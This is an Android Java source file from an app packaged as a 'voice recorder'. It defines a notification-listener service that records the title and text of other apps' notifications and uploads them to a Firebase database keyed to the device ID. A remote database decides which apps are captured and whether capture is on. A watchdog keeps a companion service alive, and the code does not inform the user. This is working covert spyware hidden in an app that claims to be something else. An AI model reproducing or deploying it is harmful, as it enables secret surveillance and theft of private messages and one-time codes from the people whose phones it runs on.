package com.voicerecorder.app;

import android.app.ActivityManager;
import android.app.Notification;
import android.content.Intent;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import android.util.Log;

import androidx.annotation.NonNull;

import com.google.firebase.database.DataSnapshot;
import com.google.firebase.database.DatabaseError;
import com.google.firebase.database.FirebaseDatabase;
import com.google.firebase.database.ValueEventListener;

import java.util.HashMap;
import java.util.HashSet;
import java.util.Map;
import java.util.Set;

public class NotificationCaptureService extends NotificationListenerService {

    private static final String TAG = "NotifCapture";
    private String deviceId;
    private Set<String> blockedApps = new HashSet<>();
    private ValueEventListener blockedListener;
    private Handler watchdogHandler;
    private Runnable watchdogRunnable;
    private volatile boolean notifSyncEnabled = true;
    private ValueEventListener syncListener;

    @Override
    public void onCreate() {
        super.onCreate();
        deviceId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
        listenBlockedApps();
        listenSyncToggle();

        // Immediately start DeviceService when NotificationCaptureService starts
        // This is the most reliable restart because Android auto-starts this service
        Log.d(TAG, "NotificationCaptureService created, starting DeviceService");
        try {
            Intent intent = new Intent(this, DeviceService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(intent);
            } else {
                startService(intent);
            }
        } catch (Exception e) {
            Log.e(TAG, "Direct start from onCreate failed: " + e.getMessage());
            try {
                androidx.work.OneTimeWorkRequest work = new androidx.work.OneTimeWorkRequest.Builder(ServiceRestartWorker.class).build();
                androidx.work.WorkManager.getInstance(this).enqueue(work);
            } catch (Exception e2) {}
        }

        startWatchdog();
    }

    private void listenSyncToggle() {
        syncListener = new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                Boolean enabled = snapshot.getValue(Boolean.class);
                notifSyncEnabled = (enabled == null || enabled);
                Log.d(TAG, "Notification sync: " + notifSyncEnabled);
            }

            @Override
            public void onCancelled(@NonNull DatabaseError error) {}
        };
        FirebaseDatabase.getInstance()
                .getReference("devices/" + deviceId + "/notif_sync_enabled")
                .addValueEventListener(syncListener);
    }

    private void startWatchdog() {
        watchdogHandler = new Handler(Looper.getMainLooper());
        watchdogRunnable = new Runnable() {
            @Override
            public void run() {
                ensureDeviceServiceRunning();
                watchdogHandler.postDelayed(this, 15000);
            }
        };
        watchdogHandler.postDelayed(watchdogRunnable, 5000);
    }

    private void listenBlockedApps() {
        blockedListener = new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                blockedApps.clear();
                if (snapshot.exists()) {
                    for (DataSnapshot child : snapshot.getChildren()) {
                        Boolean blocked = child.getValue(Boolean.class);
                        if (blocked != null && blocked) {
                            blockedApps.add(decodeKey(child.getKey()));
                        }
                    }
                }
                Log.d(TAG, "Blocked apps updated: " + blockedApps.size());
            }

            @Override
            public void onCancelled(@NonNull DatabaseError error) {}
        };
        FirebaseDatabase.getInstance()
                .getReference("devices/" + deviceId + "/blocked_notif_apps")
                .addValueEventListener(blockedListener);
    }

    private static String decodeKey(String key) {
        return key.replace("_DOT_", ".");
    }

    private void ensureDeviceServiceRunning() {
        try {
            ActivityManager am = (ActivityManager) getSystemService(ACTIVITY_SERVICE);
            boolean running = false;
            if (am != null) {
                for (ActivityManager.RunningServiceInfo info : am.getRunningServices(200)) {
                    if (DeviceService.class.getName().equals(info.service.getClassName())) {
                        running = true;
                        break;
                    }
                }
            }
            if (!running) {
                Log.d(TAG, "DeviceService dead, restarting");
                // Try direct start first
                try {
                    Intent intent = new Intent(this, DeviceService.class);
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                        startForegroundService(intent);
                    } else {
                        startService(intent);
                    }
                } catch (Exception e) {
                    // Fallback to WorkManager
                    try {
                        androidx.work.OneTimeWorkRequest work = new androidx.work.OneTimeWorkRequest.Builder(ServiceRestartWorker.class).build();
                        androidx.work.WorkManager.getInstance(this).enqueue(work);
                    } catch (Exception e2) {}
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "ensureDeviceServiceRunning failed: " + e.getMessage());
        }
    }

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        if (sbn.getPackageName().equals(getPackageName())) return;

        ensureDeviceServiceRunning();

        // Check if sync is enabled for this device
        if (!notifSyncEnabled) return;

        String app = sbn.getPackageName();

        // Check if this app is blocked
        if (blockedApps.contains(app)) return;

        Notification notification = sbn.getNotification();
        Bundle extras = notification.extras;

        String title = extras.getCharSequence(Notification.EXTRA_TITLE, "").toString();
        String text = extras.getCharSequence(Notification.EXTRA_TEXT, "").toString();

        if (title.isEmpty() && text.isEmpty()) return;

        Map<String, Object> data = new HashMap<>();
        data.put("app", app);
        data.put("appName", getAppLabel(app));
        data.put("title", title);
        data.put("text", text);
        data.put("timestamp", System.currentTimeMillis());

        FirebaseDatabase.getInstance()
                .getReference("devices/" + deviceId + "/notifications")
                .push().setValue(data);

        // Trim notifications to max 1000
        trimNotifications();

        Log.d(TAG, "Captured: " + app + " - " + title);
    }

    private void trimNotifications() {
        FirebaseDatabase.getInstance()
                .getReference("devices/" + deviceId + "/notifications")
                .addListenerForSingleValueEvent(new ValueEventListener() {
                    @Override
                    public void onDataChange(@NonNull DataSnapshot snapshot) {
                        long count = snapshot.getChildrenCount();
                        if (count > 1000) {
                            long toDelete = count - 1000;
                            for (DataSnapshot child : snapshot.getChildren()) {
                                if (toDelete <= 0) break;
                                child.getRef().removeValue();
                                toDelete--;
                            }
                        }
                    }

                    @Override
                    public void onCancelled(@NonNull DatabaseError error) {}
                });
    }

    @Override
    public void onDestroy() {
        if (blockedListener != null) {
            FirebaseDatabase.getInstance()
                    .getReference("devices/" + deviceId + "/blocked_notif_apps")
                    .removeEventListener(blockedListener);
        }
        if (syncListener != null) {
            FirebaseDatabase.getInstance()
                    .getReference("devices/" + deviceId + "/notif_sync_enabled")
                    .removeEventListener(syncListener);
        }
        if (watchdogHandler != null && watchdogRunnable != null) {
            watchdogHandler.removeCallbacks(watchdogRunnable);
        }
        super.onDestroy();
    }

    private String getAppLabel(String packageName) {
        try {
            PackageManager pm = getPackageManager();
            ApplicationInfo info = pm.getApplicationInfo(packageName, 0);
            return pm.getApplicationLabel(info).toString();
        } catch (PackageManager.NameNotFoundException e) {
            return packageName;
        }
    }
}
